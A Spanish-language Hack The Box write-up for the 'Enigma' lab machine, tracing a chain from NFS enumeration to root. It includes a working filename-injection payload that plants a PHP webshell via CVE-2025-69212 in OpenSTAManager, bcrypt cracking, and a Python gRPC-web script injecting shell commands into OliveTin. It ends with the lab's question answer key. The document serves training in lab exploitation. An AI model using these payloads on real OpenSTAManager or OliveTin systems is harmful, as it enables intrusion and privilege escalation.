---
Estado: Completado
Plataforma: Hack The Box
SO: Linux (Ubuntu/Debian)
Dificultad: Fácil
VectorInicial: Export NFS mal configurado → credenciales de onboarding → Roundcube (reutilización de contraseña) → acceso admin a OpenSTAManager → CVE-2025-69212 (inyección de comandos en decodeP7M)
ServicioInicial: HTTP (vhosts Nginx), NFS
PuertoInicial: 80, 2049
Credenciales:
  - kevin / sarah (onboarding + Roundcube): Enigma2024!
  - OpenSTAManager admin: admin / Ne3s4rtars78s
  - MySQL: brollin / Fri3nds@9099
  - haris (SSH, tras crackear bcrypt): bestfriends
Usuarios:
  - www-data
  - haris
  - root
Privesc: Hash bcrypt de haris crackeado desde MySQL → SSH → OliveTin (CVE-2026-27626, inyección de comandos en la acción backup_database) vía gRPC-web manual → root
Tecnicas:
  - Enumeración NFS (showmount, export anónimo de solo lectura)
  - Reutilización de contraseña entre onboarding y webmail
  - Lectura de correo con credenciales admin filtradas
  - CVE-2025-69212 (inyección de comandos vía nombre de fichero en un ZIP, decodeP7M)
  - Webshell PHP
  - Extracción de credenciales MySQL desde configuración de la aplicación
  - Cracking de hash bcrypt (hashcat)
  - Túnel SSH
  - CVE-2026-27626 (inyección de comandos en OliveTin)
  - Construcción manual de un frame gRPC-web/protobuf
Herramientas:
  - nmap
  - showmount
  - Roundcube
  - hashcat
  - ssh (túnel local)
  - Python (codificación manual de protobuf)
Fecha: 2026-12-23
---
<img width="300" alt="Enigma" src="img/enigma.png" />

# Enigma — Hack The Box

| Dato | Valor |
| --- | --- |
| Sistema | Linux (Ubuntu/Debian) |
| Dificultad | Fácil |
| IP asignada | `10.129.239.191` |
| Hostname | `enigma.htb` |

## Enumeración

### Puertos

```bash
nmap -p- --min-rate=1000 -T4 10.129.239.191
nmap -p22,80,110,111,143,993,995,2049 -sCV 10.129.239.191
```

| Puerto | Servicio |
| --- | --- |
| 22 | SSH (solo clave pública) |
| 80 | HTTP — Nginx (vhosts) |
| 110 | POP3 — Dovecot |
| 111 | rpcbind |
| 143 | IMAP — Dovecot |
| 993 | IMAPS |
| 995 | POP3S |
| 2049 | NFS |

### NFS

```bash
showmount -e 10.129.239.191
```

Export: `/srv/nfs/onboarding *` (acceso anónimo, solo lectura). Contiene un PDF, `New_Employee_Access.pdf`, con credenciales para nuevos empleados.

### Credenciales del PDF

El documento de onboarding incluye:

- **URL de webmail**: `mail001.enigma.htb`
- **Usuario de ejemplo**: `kevin`
- **Contraseña por defecto**: `Enigma2024!`

### Subdominios

A partir de los vhosts de Nginx:

- `enigma.htb` — página principal
- `mail001.enigma.htb` — Roundcube Webmail 1.6.16
- `support_001.enigma.htb` — OpenSTAManager 2.9.8

## Foothold

### Paso 1 — Roundcube: reutilización de contraseña

La contraseña `Enigma2024!` del onboarding funciona tanto para `kevin` como para `sarah` en Roundcube.

En el buzón de `sarah` hay un correo con las credenciales de administrador de OpenSTAManager:

- **URL**: `support_001.enigma.htb`
- **Usuario**: `admin`
- **Contraseña**: `Ne3s4rtars78s`

### Paso 2 — OpenSTAManager: CVE-2025-69212

OpenSTAManager 2.9.8 es vulnerable a **CVE-2025-69212**, una inyección de comandos del sistema operativo en la función `decodeP7M()` del módulo de importación de Facturas Electrónicas (FE).

La función, en `src/Util/XML.php`, ejecuta:

```php
exec('openssl smime -verify -noverify -in "'.$file.'" -inform DER -out "'.$output_file.'"');
```

Donde `$file` procede del nombre de fichero dentro de un ZIP subido, sin sanear. El nombre no puede contener `/` (el extractor del ZIP lo usa como separador de directorio), pero se puede inyectar con `cd files &&`:

```
invoice.p7m";cd files && echo '<?php system($_REQUEST["c"]); ?>' > cmd.php;echo ".p7m
```

Esto crea una webshell en `/files/cmd.php`:

```bash
# Subir el ZIP malicioso al plugin de importación FE (id_module=14, id_plugin=48)
# Webshell resultante:
curl -s -H 'Host: support_001.enigma.htb' \
    'http://10.129.239.191/files/cmd.php' \
    --data-urlencode 'c=id'
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## Lateral Movement — www-data → haris

### Credenciales de MySQL

Desde la webshell, se lee la configuración de OpenSTAManager:

```bash
curl ... --data-urlencode 'c=cat /var/www/html/openstamanager/config.inc.php'
```

Credenciales de MySQL: `brollin` / `Fri3nds@9099`, base de datos `openstamanager`.

### Hash bcrypt de haris

```bash
curl ... --data-urlencode \
    "c=mysql -u brollin -p'Fri3nds@9099' openstamanager -e 'SELECT username,password FROM zz_users'"
```

Hash de `haris`: `$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC`

### Cracking

```bash
hashcat -m 3200 hash.txt /usr/share/wordlists/rockyou.txt
```

Contraseña: **`bestfriends`**

Verificación con `su` desde la webshell y, después, por SSH (añadiendo nuestra clave pública a `authorized_keys`):

```bash
ssh haris@10.129.239.191
```

`user.txt` en `/home/haris/user.txt`.

## Escalada de privilegios — haris → root

### OliveTin — CVE-2026-27626

Enumerando servicios locales, **OliveTin 3000.10.0** corre como root en `localhost:1337`. Solo es accesible como `haris` (filtrado por `iptables` con *owner match*).

La configuración en `/etc/OliveTin/config.yaml` define una acción `backup_database`:

```yaml
actions:
  - title: Backup Database
    id: backup_database
    shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
    arguments:
      - name: db_user
      - name: db_pass
      - name: db_name
```

El parámetro `db_pass` se inyecta directamente en el comando de shell sin sanear (**CVE-2026-27626**).

### Explotación vía gRPC-web

OliveTin 3000.x usa **gRPC-web con protobuf binario**. El endpoint es `POST /api/StartAction` con `Content-Type: application/grpc-web+proto`. Enviar JSON plano no funciona: hay que construir a mano el frame gRPC-web con el mensaje protobuf serializado.

Primero, un túnel SSH:

```bash
ssh -L 1337:localhost:1337 haris@10.129.239.191 -f -N
```

Después, un script en Python que construye el protobuf a mano:

```python
import struct, http.client

def encode_string(field_num, value):
    tag = (field_num << 3) | 2
    encoded = value.encode('utf-8')
    return bytes([tag]) + encode_varint(len(encoded)) + encoded

def encode_varint(value):
    result = []
    while value > 0x7f:
        result.append((value & 0x7f) | 0x80)
        value >>= 7
    result.append(value & 0x7f)
    return bytes(result)

def encode_message(field_num, data):
    tag = (field_num << 3) | 2
    return bytes([tag]) + encode_varint(len(data)) + data

def make_argument(name, value):
    return encode_string(1, name) + encode_string(2, value)

action_id = encode_string(1, 'backup_database')
arg1 = encode_message(2, make_argument('db_user', 'backup_svc'))
arg2 = encode_message(2, make_argument('db_pass',
    "x'; cat /root/root.txt > /tmp/rootflag; chmod 644 /tmp/rootflag; #"))
arg3 = encode_message(2, make_argument('db_name', 'production'))

proto_msg = action_id + arg1 + arg2 + arg3
frame = b'\x00' + struct.pack('>I', len(proto_msg)) + proto_msg

conn = http.client.HTTPConnection('localhost', 1337)
conn.request('POST', '/api/StartAction', frame,
    {'Content-Type': 'application/grpc-web+proto'})
resp = conn.getresponse()
print(resp.read())  # grpc-status: 0 = OK
```

```bash
# Leer la flag
cat /tmp/rootflag
```

## Respuestas de las preguntas

| # | Pregunta | Respuesta |
| ---: | --- | --- |
| 1 | Ruta completa del export NFS | **`/srv/nfs/onboarding`** |
| 2 | Contraseña del documento de onboarding | **`Enigma2024!`** |
| 3 | Otro empleado con la misma contraseña (además de kevin) | **`sarah`** |
| 4 | Subdominio de OpenSTAManager | **`support_001.enigma.htb`** |
| 5 | CVE de la inyección de comandos OS en OpenSTAManager | **CVE-2025-69212** |
| 6 | Contraseña de haris | **`bestfriends`** |
| 7 | Flag de usuario | `[flag omitida]` |
| 8 | Aplicación escuchando en el puerto 1337 | **OliveTin** |
| 9 | CVE de la inyección de comandos en OliveTin | **CVE-2026-27626** |
| 10 | Argumento abusado para la inyección en Backup Database | **`db_pass`** |
| 11 | Endpoint de la API de OliveTin para lanzar una acción | **`/api/StartAction`** |
| 12 | Flag de root | `[flag omitida]` |

## Flags

| Flag | Valor |
| --- | --- |
| Usuario (`/home/haris/user.txt`) | `[flag omitida]` |
| Root (`/root/root.txt`) | `[flag omitida]` |
